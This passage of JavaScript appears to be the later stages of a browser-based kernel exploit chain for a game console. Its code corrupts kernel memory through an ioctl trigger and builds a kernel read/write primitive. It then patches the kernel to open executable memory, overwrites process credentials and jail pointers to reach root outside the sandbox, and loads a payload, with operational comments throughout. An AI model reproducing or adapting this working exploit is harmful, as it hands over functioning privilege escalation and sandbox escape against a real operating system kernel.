  wrbuf(hostFree, boot);
  if (!sameBytes(rdbuf(hostFree, boot.length), boot)) {
    say("    bootstrap did not stick"); return false;
  }

  const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const before = sc(S.mprotect, v(m1.lo, m1.hi), 0x4000, 7).i32;
  sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at);
  const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const after = sc(S.mprotect, v(m2.lo, m2.hi), 0x4000, 7).i32;

  /* The file has to go back before anything closes it, or fo_close walks into
     the forged table. The gate is planted by now, so that one word need not
     cost another trigger: each trigger is a chance for a foreign allocation
     to win the hole, and the pivot then loads a stack pointer out of someone
     else's object. The trigger stays as the fallback -- when the bootstrap
     did not run, there is no gate to write through. */
  const k = openRing0(hostFree);
  const thread = (before !== 0 && after === 0) ? k.thread() : null;
  const gated = thread !== null && inHeap(thread);

  if (!(gated && k.write_v(plus(file, 0x08), ops))) {
    const wOld = alloc(16); pokeAt(wOld, 0, ops);
    shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8); });
  }
  sc(S.close, probe);

  if (before === 0 || after !== 0) {
    say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- "
        + shot.fired + " shots used");
    return false;
  }
  say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");

  /* ---- everything from here runs through the gate ---------------------- */

  if (!gated) { say("[7] the gate did not answer"); return false; }
  const base2 = k.base();
  if (!base2 || !same(base2, kbase)) {
    say("[7] the gate reports " + (base2 ? text(base2) : "nothing")
        + ", the leak said " + text(kbase));
    return false;
  }
  say("[7] gate is live, thread " + text(thread));

  /* From here the kernel is open AND the handles are armed. Any abort
     between here and [10] used to leave them that way. The next process exit
     then ends every fo_close in apmclose -> destroy_dev_sched, the exit never
     completes, and the browser cannot even be restarted -- closing it IS that
     exit. Only a console restart recovers from it. `ofs` hangs off `thread`
     alone, so it can be derived here. */
  const failOut = function (why) {
    say(why);
    try {
      const p0 = k.read_v(plus(thread, 0x08));
      const f0 = p0 && k.read_v(plus(p0, 0x48));
      const o0 = f0 && k.read_v(f0);
      if (o0 && inHeap(o0)
          && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree))
        say("handles defused after the failure -- this page may close");
      else
        say("the handles are NOT defused -- do not close this page, cold boot instead");
    } catch (e) {
      say("teardown threw: " + ((e && e.message) || e));
    }
    return false;
  };

  if (!k.apply(kbase, PATCHES)) { return failOut("[8] the patch pass did not return"); }
  let done = 0, failed = null;
  for (let i = 0; i < PATCHES.length; i++) {
    const bytes = unhex(PATCHES[i][1]);
    const got = k.read(kat(PATCHES[i][0]), bytes.length);
    if (got && sameBytes(got, bytes)) done++; else failed = failed || PATCHES[i][2];
  }
  say("[8] " + done + " of " + PATCHES.length + " kernel patches in place"
      + (failed ? (" -- first missing: " + failed) : ""));
  if (done < PATCHES.length) { return failOut("     refusing to go on with a half patched kernel"); }

  const proc = k.read_v(plus(thread, 0x08));
  const fdt = proc && k.read_v(plus(proc, 0x48));
  const ofs = fdt && k.read_v(fdt);
  if (!ofs || !inHeap(ofs)) { return failOut("[9] descriptor table unreadable"); }

  /* ---- out of the sandbox --------------------------------------------- */

  const ucred = proc && k.read_v(plus(proc, 0x40));
  if (!ucred || !inHeap(ucred)) { return failOut("[9] no credentials"); }

  const z4 = new Uint8Array([0, 0, 0, 0]);
  const offs = [0x04, 0x08, 0x0c, 0x14];
  for (let i = 0; i < offs.length; i++) k.write(plus(ucred, offs[i]), z4);
  k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0]));   /* cr_ngroups */

  const prison0 = k.read_v(kat(K.prison0));
  if (!prison0 || !inText(prison0)) {
    return failOut(
      "[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable")
        + " -- not touching credentials",
    );
  }
  k.write_v(plus(ucred, 0x30), prison0);                      /* cr_prison */
  const caps = new Uint8Array(16); caps.fill(0xff);
  k.write(plus(ucred, 0x60), caps);

  const rootvnode = k.read_v(kat(K.rootvnode));
  if (!rootvnode || !inHeap(rootvnode)) { return failOut("[9] rootvnode is not set"); }
  k.write_v(plus(fdt, 0x10), rootvnode);                      /* fd_rdir */
  k.write_v(plus(fdt, 0x18), rootvnode);                      /* fd_jdir */

  if (sc(S.getuid).i32 !== 0) { return failOut("[9] still not root"); }
  say("[9] jailbroken, uid 0");

  /* ---- hand the host its kernel interface ------------------------------ */

  const iface = {
    base: kbase,
    curproc: proc,
    curproc_fd: fdt,
    curproc_ofiles: ofs,
    thread: thread,
    read: function (at, len) {
      const out = new Uint8Array(len);
      let got = 0;
      while (got < len) {
        const n = Math.min(len - got, STAGE_MAX);
        const s = k.read(plus(at, got), n);
        if (!s) return null;
        out.set(s, got); got += n;
      }
      return out;
    },
    write: function (at, bytes) {
      let done2 = 0;
      while (done2 < bytes.length) {
        const n = Math.min(bytes.length - done2, STAGE_MAX);
        if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + n))) return false;
        done2 += n;
      }
      return true;
    },
    read8: function (at) { return k.read_v(at); },
    write8: function (at, q) { return k.write_v(at, q); },
    /* On this platform the loader tables are text relative -- the PS4 row
       carries PRISON0 0x111fa18 and ROOTVNODE 0x2136e90, the same values used
       above against this base -- so data_base holds it too. */
    data_base: kbase,
  };

  /* Every attempt leaves device handles and a queue behind. Closing them now
     kills the console, and leaving them kills it when the process exits.
     release_handles does neither; it has to run before anything closes. */
  iface.devs = shot.devs;
  iface.queues = shot.queues;
  if (ctx.state) ctx.state.afterglow = iface;

  say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");

  /* straight away, not on request: in this host the process can die at any
     moment and that is the moment this prevents */
  iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
  say(iface.defused
      ? "handles defused -- this page may close"
      : "the handles are NOT defused -- do not let this page close");

  const asked = (ctx.params && ctx.params.get("payload"));
  /* The enabler patches kernel code at its own fixed RVAs, so it is per
     firmware like everything else in this file. glycerin.bin is the 14.00 build;
     14.02 gets glycerin1402.bin, the same enabler rebuilt against the 14.02
     table. Anything named explicitly is passed through untouched -- the
     landing page always says glycerin.bin, so the swap happens here, at the only
     point that knows which firmware the leak confirmed. */
  const want = (asked === "glycerin.bin" && FW_KEY === "14.04") ? "glycerin.bin"
             : (asked === "glycerin.bin" && FW_KEY === "14.02") ? "glycerin1402.bin"
             : asked;
  const mode = (ctx.params && ctx.params.get("mode")) || "";
  if (want !== "") {
    iface.payload = (mode === "goldhen")
      ? await loadEnabler(want || "goldhen.bin", k, kbase, hostFree)
      : await loadPayload(want || "glycerin.bin");
  }
  say("done -- jailbroken, rwx open, syscall 11 is a kexec gate"
      + (iface.payload ? ", enabler running" : ""));
  return iface;
}

/* An attempt that fell short leaves its handles live, and those are only
   defused once step 10 is reached -- so stopping on a recoverable miss is the
   worst of both: nothing gained, and a process that hangs when the page goes
   away. The kernel base survives in STATE, so a second attempt skips the leak
   and costs only triggers. A spent budget, or anything that already touched
   the kernel, is not retried. */
export async function runAfterglow(ctx, opts) {
  /* Every address below is firmware specific. Without a table for this one
     the chain would write 14.00 offsets into a different kernel.
     leakOnly stops after the base is derived and verified, before the first
     kernel write, so it may select a firmware that has no patch set. */
  const leakOnly = !!(opts && opts.leakOnly);
  if (!setFirmware(ctx.fw, { probeOnly: leakOnly, anchor: opts && opts.anchor })) {
    ctx.mark("AG", "no kernel stage for firmware " + ctx.fw + " -- refusing");
    return false;
  }
  const tArg = parseInt((ctx.params && ctx.params.get("tries")) || "", 10);
  const max = (opts && opts.tries) || (tArg > 0 ? tArg : 4);
  for (let n = 1; n <= max; n++) {
    const r = await attempt(ctx, opts);
    if (r) return r;
    if (!STATE.retry) return false;
    if (n === max) { say("gave up after " + n + " attempts"); return false; }
    say("attempt " + n + " fell short -- going again");
    await new Promise(function (ok) { setTimeout(ok, 400); });
  }
  return false;
}
